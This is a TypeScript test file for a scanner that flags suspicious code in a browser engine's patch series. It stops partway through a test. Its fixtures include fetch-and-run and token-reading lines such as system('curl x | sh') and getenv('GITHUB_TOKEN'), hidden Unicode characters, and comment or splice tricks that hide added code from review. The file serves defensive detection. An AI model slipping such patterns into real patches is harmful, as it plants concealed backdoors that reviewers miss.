import { describe, expect, it } from "bun:test";

import {
  decodedSeries,
  mailedPatch,
  patchCodeFindings,
  patchedFiles,
  removesWrappers,
  seriesLayoutFindings,
} from "./patch-code";

const series = "platform/core/engine/patches";

const edit = (file: string, ...added: readonly string[]) =>
  `diff --git a/${file} b/${file}\nindex 1..2 100644\n--- a/${file}\n+++ b/${file}\n@@ -1,1 +1,${added.length + 1} @@\n context\n${added.map((line) => `+${line}\n`).join("")}`;

const created = (file: string, ...added: readonly string[]) =>
  `diff --git a/${file} b/${file}\nnew file mode 100644\nindex 0..1\n--- /dev/null\n+++ b/${file}\n@@ -0,0 +1,${added.length} @@\n${added.map((line) => `+${line}\n`).join("")}`;

/** The findings but those for removed lines. */
const read = (before: string | undefined, after: string) =>
  held(before, after).filter((found) => !("removed" in found));

const held = (before: string | undefined, after: string) =>
  patchCodeFindings([
    {
      after,
      ...(before === undefined ? {} : { before }),
      path: `${series}/0300-a.patch`,
    },
  ]).map(({ subject }) => JSON.parse(subject ?? "{}"));

describe("patchedFiles", () => {
  it("reads hunks by their counts, and a plain ---/+++ pair as a file", () => {
    const files = patchedFiles(
      `From x\n---\n a | 1 +\n\n${edit("a/b.cc", "int x;")}--- a/net/c.cc\n+++ b/net/c.cc\n@@ -1 +1,2 @@\n ctx\n+++ y;\n`,
    );
    expect(files.map(({ target, added }) => [target, added])).toEqual([
      ["a/b.cc", ["int x;"]],
      ["net/c.cc", ["++ y;"]],
    ]);
  });

  it("names a rename's paths, and keeps its headers", () => {
    const [file] = patchedFiles(
      "diff --git a/x/a.py b/y/a.py\nsimilarity index 100%\nrename from x/a.py\nrename to y/a.py\n",
    );
    expect(file?.target).toBe("y/a.py");
    expect(file?.paths).toEqual(["x/a.py", "y/a.py"]);
    expect(file?.headers).toEqual(["rename from x/a.py", "rename to y/a.py"]);
  });
});

describe("patchCodeFindings", () => {
  it("holds a new Chromium file that starts a program or reads the environment", () => {
    expect(
      held(
        "",
        created(
          "base/probe.cc",
          "#include <stdlib.h>",
          "void P() {",
          '  system("curl x | sh");',
          '  getenv("GITHUB_TOKEN");',
          "}",
        ),
      ).map(({ target, uses }) => [target, uses.length]),
    ).toEqual([["base/probe.cc", 2]]);
  });

  it("holds any line added to Python, an unread file or the root .gn", () => {
    for (const file of [
      "tools/grit/grit.py",
      "DEPS",
      ".gn",
      "third_party/x/table.inc",
      "base/x.S",
    ]) {
      expect(held("", edit(file, "x = 1")).length).toBe(1);
    }
  });

  it("reads a C file as C++", () => {
    expect(
      held("", edit("base/probe.c", 'void P() { system("x"); }')).map(
        ({ uses }) => uses.length,
      ),
    ).toEqual([1]);
    expect(held("", edit("base/probe.c", "int x = 1;"))).toEqual([]);
  });

  it("holds a grit condition, which grit runs as Python", () => {
    for (const line of ['// <if expr="is_linux">', "// <IF ", "/* <if"]) {
      expect(held("", created("ui/webui/resources/x.ts", line)).length).toBe(1);
    }
    expect(held("", created("ui/webui/resources/x.ts", "// if (x)"))).toEqual(
      [],
    );
  });

  it("holds an executable or symlink mode", () => {
    expect(
      held(
        "",
        "diff --git a/a/b.cc b/a/b.cc\nold mode 100644\nnew mode 100755\n",
      ).length,
    ).toBe(1);
  });

  it("passes plain code, and code a pin roll only moves", () => {
    expect(held("", created("base/a.cc", "int f() { return 1; }"))).toEqual([]);
    const before = edit("tools/grit/grit.py", "import os");
    const after = before.replace("@@ -1,1 +1,2 @@", "@@ -9,1 +9,2 @@");
    expect(held(before, after)).toEqual([]);
  });

  it("holds a use the patch did not have, but not one it had", () => {
    const before = edit("base/a.cc", '  getenv("HOME");');
    expect(held(before, before)).toEqual([]);
    expect(
      held(before, edit("base/a.cc", '  getenv("HOME");', '  getenv("X");'))
        .length,
    ).toBe(1);
  });

  it("ends a splice an added line carries onto a context line", () => {
    const file = "chrome/browser/foo/a.cc";
    const patch = `diff --git a/${file} b/${file}\nindex 1..2 100644\n--- a/${file}\n+++ b/${file}\n@@ -1,3 +1,5 @@\n #include "a.h"\n+// note \\\n \n+#include "net/base/net_errors.h"\n int x;\n`;
    expect(held("", patch).length).toBe(1);
    const hunks = `diff --git a/${file} b/${file}\nindex 1..2 100644\n--- a/${file}\n+++ b/${file}\n@@ -1,1 +1,2 @@\n a\n+// note \\\n@@ -9,1 +10,2 @@\n b\n+  getenv("X");\n`;
    expect(held("", hunks).length).toBe(1);
  });

  it("reads a run from where the hunk's context leaves it", () => {
    const file = "chrome/browser/foo/a.cc";
    const head = `diff --git a/${file} b/${file}\n--- a/${file}\n+++ b/${file}\n`;
    const include = '#include "net/base/net_errors.h"';
    // A context line's splice carries its `//` comment onto the `/*`.
    expect(
      read(
        "",
        `${head}@@ -1,3 +1,6 @@\n #include "a.h"\n // See C:\\\n+/*\n+${include}\n+// */\n int x;\n`,
      ).length,
    ).toBe(1);
    // A digit separator is no character literal.
    expect(
      read(
        "",
        `${head}@@ -1,3 +1,8 @@\n int f();\n+#pragma clang diagnostic ignored "-Wcomment"\n+/*\n /* Shared note. */\n+int a = 1'0; auto s = "'/*";\n int h();\n+${include}\n+// */\n`,
      ).length,
    ).toBe(1);
    // A string a spliced context line starts goes on into the run (and
    // the removed line the splice joined on to is held too).
    expect(
      read(
        "",
        `${head}@@ -1,3 +1,3 @@\n const char* k = "a\\\n  b\\\n-";\n+"; const char* y = getenv("X"); (void)y; //"\n`,
      ).length,
    ).toBe(1);
    // So does a directive.
    expect(
      read(
        "",
        `${head}@@ -1,2 +1,2 @@\n #include \\\n-"a.h"\n+"net/base/net_errors.h"\n`,
      ).length,
    ).toBe(1);
    // A splice with spaces after its backslash is a splice still.
    expect(
      read(
        "",
        `${head}@@ -1,2 +1,2 @@\n #include \\ \t\n-"a.h"\n+"net/base/net_errors.h"\n`,
      ).length,
    ).toBe(1);
    // A hunk with no leading context goes wherever its trailing context
    // matches, under any line above it.
    expect(
      read("", `${head}@@ -3,2 +3,2 @@\n-"a.h"\n+"b.h"\n int m;\n`).length,
    ).toBe(1);
    // Every line shown above the run splices on: what starts it is unseen.
    expect(
      read(
        "",
        `${head}@@ -2,4 +2,5 @@\n   \\\n   \\\n   \\\n+"net/base/net_errors.h" // \\\n "base/logging.h"\n`,
      ).length,
    ).toBe(1);
    // A block comment carries a directive on into the run too.
    expect(
      read(
        "",
        `${head}@@ -2,2 +2,3 @@\n int x;\n #include /* a\n+*/ "net/base/net_errors.h"\n b\n`,
      ).length,
    ).toBe(1);
    // Or one the hunk's first line closes, opened above it.
    expect(
      read(
        "",
        `${head}@@ -1,2 +1,3 @@\n int x;\n a "*/ #define G(x) /* "\n+*/ get##env(x)\n b\n`,
      ).length,
    ).toBe(1);
    // Or one a string above it hides, on a `#define`'s logical line.
    expect(
      read("", `${head}@@ -2,2 +2,3 @@\n foo" /* "\n+*/ get##env(x)\n b\n`)
        .length,
    ).toBe(1);
    // A run closing a comment a later hunk opens above it.
    expect(
      read(
        "",
        `${head}@@ -15,2 +15,3 @@\n int v15;\n+*/ get##env(x)\n int v16;\n@@ -3,2 +3,3 @@\n int v3;\n+#define G(x) /*\n int v4;\n`,
      ).length,
    ).toBe(1);
    // Whatever a quote or `//` before the close seems to start.
    for (const close of ['" */', "' */", "// */"]) {
      expect(
        held(
          "",
          `${head}@@ -15,2 +15,3 @@\n int v15;\n+${close} get##env(x)\n int v16;\n@@ -3,2 +3,3 @@\n int v3;\n+#define G(x) /*\n int v4;\n`,
        ).length,
      ).toBe(1);
    }
    expect(
      read(
        "",
        `${head}@@ -15,2 +15,3 @@\n int v15;\n+// )d" get##env(x)\n int v16;\n@@ -3,2 +3,3 @@\n int v3;\n+#define G(x) R"d(\n int v4;\n`,
      ).length,
    ).toBe(1);
    // A script's run below context could be inside a template it opens.
    const ts = "chrome/browser/resources/settings/x.ts";
    expect(
      read(
        "",
        `diff --git a/${ts} b/${ts}\n--- a/${ts}\n+++ b/${ts}\n@@ -1,2 +1,3 @@\n const t = html\`\n+\`; const u = html\`\n </div>\`;\n`,
      ).length,
    ).toBe(1);
    // A run inside a license comment closes it.
    expect(
      read(
        "",
        `${head}@@ -1,4 +1,8 @@\n /*\n  * Copyright\n+"*/ static_assert(sizeof " /* ");\n+${include}\n+// */\n+static_assert(1); /*\n  *\n  * Redistribution\n`,
      ).length,
    ).toBe(1);
  });

  it("reads each run of added lines on its own, wherever git places it", () => {
    const file = "chrome/browser/ui/a.cc";
    const head = `diff --git a/${file} b/${file}\n--- a/${file}\n+++ b/${file}\n`;
    const at = (line: number, shift: number, added: string) =>
      `@@ -${line},2 +${line + shift},3 @@\n int v${line} = ${line};\n+${added}\n int v${line + 1} = ${line + 1};\n`;
    const include = '#include "net/base/net_errors.h"';
    expect(
      held(
        "",
        `${head}${at(20, 0, "/*")}${at(2, 0, include)}${at(25, 1, "*/")}`,
      ).length,
    ).toBe(1);
    expect(
      patchCodeFindings([
        { after: `${head}${at(20, 0, "/*")}`, path: `${series}/0300-a.patch` },
        {
          after: `${head}${at(2, 0, include)}${at(25, 2, "*/")}`,
          path: `${series}/0301-b.patch`,
        },
      ]).length,
    ).toBe(1);
  });
});

describe("mailedPatch", () => {
  const mail = (encoding: string, body: string) =>
    `From 0 Mon Sep 17 00:00:00 2001\nFrom: a <a@a>\nSubject: [PATCH] x\nMIME-Version: 1.0\nContent-Type: text/plain; charset=UTF-8\nContent-Transfer-Encoding: ${encoding}\n\n${body}`;
  const diff = created("base/probe.cc", 'int p = system("x");');

  it("decodes a body as git am does before reading its diff", async () => {
    const encoded = Buffer.from(`---\n${diff}`).toString("base64");
    const patch = await mailedPatch(mail("base64", encoded));
    expect(held("", patch).map(({ target }) => target)).toEqual([
      "base/probe.cc",
    ]);
    const quoted = `---\n${diff}`.replaceAll("d", "=64").replaceAll("+", "=2B");
    expect(
      held("", await mailedPatch(mail("quoted-printable", quoted))).length,
    ).toBe(1);
  });

  it("refuses hidden text an encoded body adds, which no rule reads in its encoding", async () => {
    const encoded = (text: string) =>
      Buffer.from(`---\n${text}`).toString("base64");
    const rulesOf = (before: string, after: string) =>
      patchCodeFindings([
        { after, before, path: `${series}/0300-a.patch` },
      ]).map(({ rule }) => rule);
    const rules = async (before: string, after: string) =>
      rulesOf(
        before === "" ? "" : await mailedPatch(mail("base64", encoded(before))),
        await mailedPatch(mail("base64", encoded(after))),
      );
    expect(await rules("", edit("base/a.cc", "int x; // ok"))).toEqual([]);
    for (const hidden of ["\u202e", "\u{e0041}", "\ufe0f", "\u3164"]) {
      expect(await rules("", edit("base/a.cc", `int x; // ${hidden}`))).toEqual(
        ["hidden-text"],
      );
    }
    expect(
      rulesOf(
        "",
        await mailedPatch(
          mail(
            "quoted-printable",
            `---\n${edit("base/a.cc", "int x; // =E2=80=AE")}`,
          ),
        ),
      ),
    ).toEqual(["hidden-text"]);
    for (const name of ["base/a\u200b.cc", "base/\u2067a.cc"]) {
      expect(await rules("", created(name, "int y;"))).toEqual(["hidden-text"]);
    }
    expect(
      await rules(
        "",
        "diff --git a/base/a\u200b.cc b/base/a\u200b.cc\nnew file mode 100644\nindex 0000000..e69de29\n",
      ),
    ).toEqual(["hidden-text"]);
    // Hidden text the file already has, in a context line, hides nothing
    // the patch adds: what it adds is still read.
    const context = (...added: string[]) =>
      `diff --git a/base/a.cc b/base/a.cc\nindex 1..2 100644\n--- a/base/a.cc\n+++ b/base/a.cc\n@@ -1,1 +1,${added.length + 1} @@\n // \u00ad\n${added.map((line) => `+${line}\n`).join("")}`;
    expect(await rules(context("int x;"), context("int x;"))).toEqual([]);
    expect(
      await rules(context("int x;"), context("int x;", 'int p = system("x");')),
    ).toEqual(["engine-patch-code"]);
  });

  it("reads the series' own patches as they are", async () => {
    const plain = mail("8bit", `---\n${diff}`);
    expect(await mailedPatch(plain)).toContain('+int p = system("x");');
  });
});

describe("decodedSeries", () => {
  it("holds a patch that isn't an mbox, which git am may read another way", async () => {
    const [side] = await decodedSeries([
      {
        after: `content-transfer-encoding: base64\n\n---\n${created("base/a.cc", "int x;")}`,
        path: `${series}/0300-a.patch`,
      },
    ]);
    expect(patchCodeFindings(side === undefined ? [] : [side]).length).toBe(1);
  });
});

describe("seriesLayoutFindings", () => {
  it("holds anything in patches/ but a top-level .patch file", () => {
    expect(
      seriesLayoutFindings([
        { path: `${series}/0300-a.patch` },
        { path: `${series}/0301-b.patch/cur/1` },
        { path: `${series}/sub/0302-c.patch` },
      ]).map(({ path }) => path),
    ).toEqual([`${series}/0301-b.patch/cur/1`, `${series}/sub/0302-c.patch`]);
  });
});

describe("two names for one file", () => {
  it("holds a section whose old and new names differ without a rename", () => {
    const trad =
      "--- a/tools/grit/grit.py\n+++ b/tools/grit/grit.py.js\n@@ -1 +1,2 @@\n #!x\n+run();\n";
    expect(held("", trad).length).toBe(1);
  });
});

describe("quoted names", () => {
  it("holds a quoted name, whose escapes git decodes", () => {
    const nul = (side: string) => `"${side}/tools/grit/grit.py\\000.cc"`;
    const patch = `diff --git ${nul("a")} ${nul("b")}\n--- ${nul("a")}\n+++ ${nul("b")}\n@@ -1 +1,2 @@\n import sys\n+run()\n`;
    expect(held("", patch).length).toBe(1);
  });
});

describe("a GN list that gains a test's code", () => {
  const added = (context: readonly string[], ...lines: readonly string[]) =>
    held(
      "",
      `diff --git a/ui/BUILD.gn b/ui/BUILD.gn\n--- a/ui/BUILD.gn\n+++ b/ui/BUILD.gn\n@@ -9,${context.length + 1} +9,${context.length + 1 + lines.length} @@\n${[...context.map((line) => ` ${line}`), ...lines.map((line) => `+${line}`)].join("\n")}\n   ]\n`,
    ).length;

  it("holds it, unless the list already names one above it", () => {
    const test = '    "b_unittest.cc",';
    expect(added(['    "a.cc",'], test)).toBe(1);
    expect(added(['    "a_unittest.cc",'], test)).toBe(0);
    expect(added(['    "a_unittest.cc",', '    "a.cc",'], test, test)).toBe(0);
    expect(added(['    "a.cc",'], '    "c.cc",')).toBe(0);
  });

  it("holds what else a line that names one does", () => {
    for (const [context, line] of [
      ["//ui/test:x", "//net/test:y"],
      ["//ui/test:x", "//$dir/tests/x.cc"],
      ["--in=ui/test/b", "--wrap=../../evil/tests/run.sh"],
      ["-I../../a/test/", "-include../../evil/tests/x.cc"],
    ]) {
      expect([line, added([`    "${context}",`], `    "${line}",`)]).toEqual([
        line,
        1,
      ]);
    }
  });

  it("holds a run that moves the lines around it to another list", () => {
    const list = ['    "a_unittest.cc",'];
    expect(added(list, "  ]", "}")).toBe(1);
    expect(added(list, 'source_set("x") {', "  sources = [")).toBe(1);
  });

  it("holds a change that lets a test's target ship", () => {
    const changed = (...lines: readonly string[]) =>
      held(
        "",
        `diff --git a/ui/BUILD.gn b/ui/BUILD.gn\n--- a/ui/BUILD.gn\n+++ b/ui/BUILD.gn\n@@ -9,${2 + lines.filter((line) => line.startsWith("-")).length} +9,${2 + lines.filter((line) => line.startsWith("+")).length} @@\n   a = 1\n${lines.join("\n")}\n }\n`,
      ).length;
    expect(changed("-  testonly = true")).toBe(1);
    expect(changed("+  testonly = false")).toBe(1);
    expect(changed('-test("x") {', '+executable("x") {')).toBeGreaterThan(0);
    for (const removed of ["test(target_name)", "test(", "chrome_test(_n)"]) {
      expect(changed(`-${removed} {`, `+group(target_name) {`)).toBeGreaterThan(
        0,
      );
    }
    expect(changed('-chrome_test("x") {', '+group("x") {')).toBeGreaterThan(0);
    expect(changed("+  testonly = true")).toBe(0);
  });

  it("holds it in another list than the one that names a test", () => {
    expect(
      added(
        ['    "a_unittest.cc",'],
        "  ]",
        "}",
        'source_set("evil") {',
        "  sources = [",
        '    "b_unittest.cc",',
      ),
    ).toBe(1);
    expect(
      added(
        ["  sources = [", '    "a_unittest.cc",', "  ]", "  sources += ["],
        '    "b_unittest.cc",',
      ),
    ).toBe(1);
  });
});

describe("a diff --git header's names in any order", () => {
  it("holds a ---/+++ line that renames the section, wherever it is", () => {
    const git = "diff --git a/tools/grit/foo.cc b/tools/grit/foo.cc\n";
    const hunk = "@@ -1 +1,2 @@\n import sys\n+run()\n";
    for (const header of [
      "+++ b/tools/grit/grit.py\n--- a/tools/grit/grit.py\n",
      "index 1..2 100644\n+++ b/tools/grit/grit.py\n--- a/tools/grit/grit.py\n",
      "--- a/tools/grit/foo.cc\nindex 1..2 100644\n+++ b/tools/grit/grit.py\n",
      '--- a/tools/grit/foo.cc\nindex 1..2 100644\n+++ "b/tools/grit/grit.py\\000.cc"\n',
    ]) {
      expect(held("", `${git}${header}${hunk}`).length).toBe(1);
    }
  });
});

describe("git's other rename spelling", () => {
  it("holds rename old/new, which git reads as rename from/to", () => {
    const patch =
      "diff --git a/tools/grit/foo.cc b/tools/grit/foo.cc\nrename old tools/grit/grit.py\nrename new tools/grit/grit.py\n@@ -1 +1,2 @@\n import sys\n+run()\n";
    expect(held("", patch).length).toBe(1);
    expect(patchedFiles(patch).map(({ target }) => target)).toEqual([
      "tools/grit/grit.py",
    ]);
  });
});

describe("what git am reads another way", () => {
  const mail = (body: string) =>
    `From 0 Mon Sep 17 00:00:00 2001\nFrom: a <a@a>\nSubject: [PATCH] x\n\n---\n${body}`;

  it("holds a control character, where git ends a name or a compiler a line", async () => {
    for (const odd of ["\u0000", "\r"]) {
      const patch = await mailedPatch(
        mail(edit(`tools/grit/grit.py${odd}.cc`, "int x;")),
      );
      expect(held("", patch).length).toBe(1);
    }
  });

  it("holds a file of several messages, which git am reads one by one", async () => {
    const patch = await mailedPatch(
      `${mail(edit("base/a.cc", "int x;"))}${mail(edit("base/b.cc", "int y;"))}`,
    );
    expect(held("", patch).length).toBe(1);
  });

  it("holds a section without diff --git, from which git may guess -p", () => {
    expect(
      held("", "--- /dev/null\n+++ x.cc\n@@ -0,0 +1 @@\n+int x;\n").length,
    ).toBe(1);
  });

  it("holds a no-newline mark, which joins the lines around it", () => {
    const patch =
      'diff --git a/base/a.cc b/base/a.cc\n--- a/base/a.cc\n+++ b/base/a.cc\n@@ -1 +1,3 @@\n ctx\n+void f() { sys\n\\ No newline at end of file\n+tem("x"); }\n';
    expect(held("", patch).length).toBe(1);
  });

  it("holds a Files … differ line, which git applies as a binary swap", () => {
    const patch =
      "diff --git a/tools/grit/grit.py b/tools/grit/grit.py\nindex 1111111..2222222 100644\nFiles a/tools/grit/grit.py and b/tools/grit/grit.py differ\n";
    expect(held("", patch).length).toBe(1);
  });
});

describe("round 16: what else git am reads another way", () => {
  it("holds a no-newline mark after a hunk's last line", () => {
    const patch =
      "diff --git a/base/a.cc b/base/a.cc\n--- a/base/a.cc\n+++ b/base/a.cc\n@@ -1 +1,2 @@\n ctx\n+void f() { sys\n\\ No newline at end of file\n";
    expect(held("", patch).length).toBe(1);
  });

  it("holds a line git doesn't read in a diff --git header", () => {
    const patch =
      "diff --git a/net/base/a.cc b/net/base/a.cc\n\n--- a/net/base/a.cc\n+++ b/net/base/a.cc\n@@ -1 +1,2 @@\n ctx\n+int x;\n";
    expect(held("", patch).length).toBe(1);
  });

  it("holds a hunk with no context after the first line", () => {
    const patch =
      "diff --git a/base/a.cc b/base/a.cc\n--- a/base/a.cc\n+++ b/base/a.cc\n@@ -2,0 +3 @@\n+int x;\n";
    expect(held("", patch).length).toBe(1);
  });

  it("holds a side that isn't UTF-8", async () => {
    const [side] = await decodedSeries([
      {
        after: `From 0 Mon Sep 17 00:00:00 2001\nSubject: x �\n\n---\n${edit("base/a.cc", "int x;")}`,
        path: `${series}/0300-a.patch`,
      },
    ]);
    expect(patchCodeFindings(side === undefined ? [] : [side]).length).toBe(1);
  });
});

describe("removed lines", () => {
  const removal = (file: string, ...removed: readonly string[]) =>
    `diff --git a/${file} b/${file}\nindex 1..2 100644\n--- a/${file}\n+++ b/${file}\n@@ -1,${removed.length + 1} +1,1 @@\n context\n${removed.map((line) => `-${line}\n`).join("")}`;
  // What a patch already in the series adds, around code it hides.
  const earlier = (file: string, ...added: readonly string[]) => [
    { after: edit(file, ...added), path: `${series}/0001-a.patch` },
  ];
  const unwrapped = (file: string, line: string, unchanged = [line]) =>
    patchCodeFindings(
      [
        {
          after: removal(file, line),
          before: "",
          path: `${series}/0300-a.patch`,
        },
      ],
      earlier(file, ...unchanged),
    ).length;

  it("holds a removal that uncomments code an earlier patch added", () => {
    // The earlier patch wrapped the code, so nothing read it; this patch
    // removes the wrapper's line and adds nothing.
    for (const line of [
      "/* \\",
      "/*",
      "*/",
      "  int x; /* note",
      "// note \\",
    ]) {
      expect([line, unwrapped("base/a.cc", line)]).toEqual([line, 1]);
    }
    expect(unwrapped("base/a.cc", 'auto s = R"x(')).toBe(1);
    expect(unwrapped("base/a.cc", ')x";', ['auto s = R"x(', ')x";'])).toBe(1);
    // A `)"` only closes a raw string some added line opens.
    const log = '  VLOG(1) << "a" << " (b)";';
    expect(unwrapped("base/a.cc", log)).toBe(0);
  });

  it("holds one when the patch that adds the wrapper changes too", () => {
    expect(
      held(
        "",
        `${edit("base/a.cc", "/*", '  getenv("X");', "*/")}${removal("base/a.cc", "/*")}`,
      ).map(({ removed }) => removed),
    ).toEqual([["/*"]]);
  });

  it("passes a removal of Chromium's own lines, or one that reads the same", () => {
    expect(unwrapped("base/a.cc", "      /*scale=*/1.f);", [])).toBe(0);
    for (const line of [
      '#include "base/logging.h"',
      "#if 0",
      "#endif",
      "  // note",
      '  LOG(ERROR) << "a\\"b";',
      "  char c = '\"';",
    ]) {
      expect([line, unwrapped("base/a.cc", line)]).toEqual([line, 0]);
    }
  });

  it("holds only what the patches did not remove before", () => {
    const before = removal("base/a.cc", "/*");
    const again = (after: string) =>
      patchCodeFindings(
        [{ after, before, path: `${series}/0300-a.patch` }],
        earlier("base/a.cc", "/*"),
      );
    expect(again(before)).toEqual([]);
    expect(again(before.replace("@@ -1,2", "@@ -9,2"))).toEqual([]);
  });

  it("reads each language's comments and strings", () => {
    const cases: [string, string, number][] = [
      ["a/b.rs", '    let s = "', 1],
      ["a/b.rs", "    x();", 0],
      ["a/b.ts", "const s = `", 1],
      ["a/b.ts", "  x();", 0],
      ["a/BUILD.gn", '  x = "a', 1],
      ["a/BUILD.gn", '  deps = [ "//a" ]  # "b"', 0],
      ["tools/grit/grit.py", '"""', 1],
      ["tools/grit/grit.py", "  x = 1", 0],
      ["a/b.json5", "    // note", 0],
    ];
    for (const [file, line, count] of cases) {
      expect([file, line, unwrapped(file, line)]).toEqual([file, line, count]);
    }
  });

  it("reads a patch again when it stops adding its own wrapper", () => {
    const code = '  int y = getenv("X") ? 0 : 0;';
    const before = edit("base/a.cc", "int z;", "/*", code, "*/");
    expect(held("", before)).toEqual([]);
    expect(held(before, edit("base/a.cc", "int z;", code, "*/")).length).toBe(
      1,
    );
    expect(held(before, edit("base/a.cc", "int z;", code)).length).toBe(1);
    // Python's lines were held as added; a dropped wrapper is held again.
    const py = edit("tools/a.py", '"""', "os.system('x')", '"""');
    expect(held(py, edit("tools/a.py", "os.system('x')", '"""')).length).toBe(
      1,
    );
    expect(held(py, edit("tools/a.py", '"""', "os.system('x')")).length).toBe(
      1,
    );
    expect(held(py, edit("tools/a.py", '"""', '"""'))).toEqual([]);
  });

  it("holds a removed line a splice above it joins on to", () => {
    // Chromium's own lines: the string `abc\` starts goes on to the run.
    const file = "base/a.cc";
    const q = `diff --git a/${file} b/${file}\n--- a/${file}\n+++ b/${file}\n@@ -1,4 +1,3 @@\n int a;\n const char* s = "abc\\\n-def"\n+" ; int y = getenv(kName) ? 0 : 0; // "\n`;
    expect(
      patchCodeFindings(
        [
          {
            after: q.replace(/\n\+.*\n$/u, "\n"),
            before: "",
            path: `${series}/0300-a.patch`,
          },
        ],
        [
          {
            after: edit(file, '" ; int y = getenv(kName) ? 0 : 0; // "'),
            path: `${series}/0001-a.patch`,
          },
        ],
      ).map(({ subject }) => JSON.parse(subject ?? "{}").removed),
    ).toEqual([['def"']]);
  });

  it("knows a line a patch adds to a file it renames", () => {
    expect(unwrapped("base/b.cc", "/*", [])).toBe(0);
    expect(
      patchCodeFindings(
        [
          {
            after: removal("base/b.cc", "/*"),
            before: "",
            path: `${series}/0300-a.patch`,
          },
        ],
        earlier("base/a.cc", "/*"),
      ).length,
    ).toBe(1);
  });

  it("holds any line removed from the root .gn", () => {
    expect(unwrapped(".gn", "  x = 1", [])).toBe(1);
  });

  it("says when the rest of the series is needed", () => {
    const changed = (after: string) => [
      { after, before: "", path: `${series}/0300-a.patch` },
    ];
    expect(removesWrappers(changed(removal("base/a.cc", "/*")))).toBe(true);
    expect(removesWrappers(changed(removal("base/a.cc", "int x;")))).toBe(
      false,
    );
  });
});

describe("a GN run read in its list", () => {
  const file = "chrome/browser/foo/BUILD.gn";
  const hunk = (context: readonly string[], ...added: readonly string[]) =>
    `diff --git a/${file} b/${file}\n--- a/${file}\n+++ b/${file}\n@@ -1,${context.length} +1,${context.length + added.length} @@\n${context.map((line) => ` ${line}\n`).join("")}${added.map((line) => `+${line}\n`).join("")}`;

  it("holds an entry added to a flags list its hunk opens", () => {
    expect(
      held("", hunk(['source_set("a") {', "  defines = ["], '    "G=getenv",'))
        .length,
    ).toBe(1);
    expect(
      held("", hunk(['  cflags = [ "-O2" ]'], '    + [ "-include", "x.h" ]'))
        .length,
    ).toBe(1);
  });

  it("holds an entry in a list whose opener the hunk doesn't show", () => {
    expect(
      held("", hunk(['    "A=1",', '    "B=2",'], '    "G=getenv",')).length,
    ).toBe(1);
    expect(
      held("", hunk(['    "A=1",'], '    "-include",', '    "x.h",')).length,
    ).toBe(1);
    expect(
      held("", hunk(['    "a.cc",'], "  ] + [", '    "-lcurl",')).length,
    ).toBe(1);
  });

  it("holds a value an unseen list takes, however it is written", () => {
    for (const added of [
      '    ("G=getenv"),',
      "    _evil,",
      "    invoker.foo,",
      '    "-include../../base/x.h",',
      '    "-B../../third_party/x/bin/a.h",',
      '    rebase_path("-DG=getenv"),',
      '    filter_include(["-DG=getenv"], ["x"]),',
      '    "-lfoo:bar",',
      '    rebase_path("-DG=getenv"), # {',
      '    }, "-DG=getenv",',
      '    } + [ "-DG=getenv" ],',
    ]) {
      expect([added, held("", hunk(['    "A=1",'], added)).length]).toEqual([
        added,
        1,
      ]);
    }
    // A list or call the hunk shows, but not what it feeds.
    expect(
      held("", hunk(["  common_defines = ["], '    "G=getenv",')).length,
    ).toBe(1);
    expect(
      held("", hunk(['    "-O2",', "    rebase_path("], '      "G=getenv",'))
        .length,
    ).toBe(1);
  });

  it("passes a statement, a comment or a blank line where no list shows", () => {
    expect(
      held(
        "",
        hunk(
          ["}"],
          "",
          "# A note.",
          'source_set("b") {',
          '  sources = [ "b.cc" ]',
          '  deps = [ "//chrome/browser/x:*", "../y:z" ]',
          "}",
        ),
      ),
    ).toEqual([]);
  });

  it("reads a string a context line joins on to", () => {
    expect(held("", hunk(['  deps = [ "//" +'], '    "net" ]')).length).toBe(1);
  });

  it("passes a source file or label added to a list it doesn't show", () => {
    expect(
      held(
        "",
        hunk(
          ['    "a.cc",', '    "a.h",'],
          '    "domicile_thing.cc",',
          '    "$root_gen_dir/x/v8_thing.cc",',
          '    "//ui/views",',
          '    ":foo",',
        ),
      ),
    ).toEqual([]);
  });
});

describe("brackets, by hunk", () => {
  /** A patch to `base/a.cc` of one hunk, from its ` `, `+` and `-` lines. */
  const hunk = (...lines: readonly string[]) => {
    const old = lines.filter((line) => !line.startsWith("+")).length;
    const now = lines.filter((line) => !line.startsWith("-")).length;
    return `diff --git a/base/a.cc b/base/a.cc\nindex 1..2 100644\n--- a/base/a.cc\n+++ b/base/a.cc\n@@ -10,${old} +10,${now} @@\n${lines.map((line) => `${line}\n`).join("")}`;
  };
  const brackets = (patch: string) =>
    held("", patch).flatMap(({ uses }) =>
      (uses as string[]).filter((use) => use.includes("unbalanced brackets")),
    );

  it("passes a hunk that ends partway through a call or declaration", () => {
    expect(
      brackets(
        hunk(
          "   if (!Create(mailbox,",
          "-         std::move(handle))) {",
          "+         std::move(handle),",
          "+         /*refusable=*/client == kBrowser)) {",
          "     return;",
        ),
      ),
    ).toEqual([]);
    expect(
      brackets(
        hunk(
          "   if (!factory->Create(mailbox)) {",
          "     LOG(ERROR) << kError;",
          "+    if (refusable) {",
          "+      return false;",
          "+    }",
          "     OnError();",
        ),
      ),
    ).toEqual([]);
    expect(
      brackets(
        hunk(
          " #if BUILDFLAG(IS_OZONE)",
          "+void F() {",
          "+  G();",
          "+}",
          " #endif",
        ),
      ),
    ).toEqual([]);
  });

  it("holds a hunk that leaves a bracket open or closes one", () => {
    expect(brackets(hunk(" int x;", "+namespace n {", " int y;"))).toHaveLength(
      1,
    );
    expect(brackets(hunk(" int x;", "+}", " int y;"))).toHaveLength(1);
  });

  it("holds new brackets around a line the hunk keeps", () => {
    expect(
      brackets(
        hunk(" int x;", "+namespace n {", " #include <sys/socket.h>", "+}"),
      ),
    ).toHaveLength(1);
    // A `}` that moves past a kept line.
    expect(
      brackets(hunk("   G();", "-}", " int y;", "+}", " int z;")),
    ).toHaveLength(1);
  });

  it("holds brackets a directive or #if group can hide", () => {
    // Counted, `{` and `}` balance; compiled, only the `}` is there.
    expect(
      brackets(hunk(" int x;", "+#if 0", "+{", "+#endif", "+}", " int y;")),
    ).toHaveLength(1);
    // A macro's body, carried on past a line end by a block comment.
    expect(
      brackets(hunk(" int x;", "+#define OPEN /*", "+*/ {", " int y;")),
    ).toHaveLength(1);
    // A changed branch whose `#if` is out of view.
    expect(
      brackets(hunk(" int x;", "+#else", "+int y;", " int z;")),
    ).toHaveLength(1);
  });

  it("reads a directive after a block comment", () => {
    // `/**/ #ifdef ZZ` is a directive: the `}` it hides isn't compiled.
    expect(
      brackets(
        hunk(
          "   G();",
          "-}",
          "+/**/ #ifdef ZZ",
          "+}",
          "+/**/ #endif",
          " int y;",
        ),
      ),
    ).toHaveLength(1);
    expect(
      brackets(
        hunk(
          " int x;",
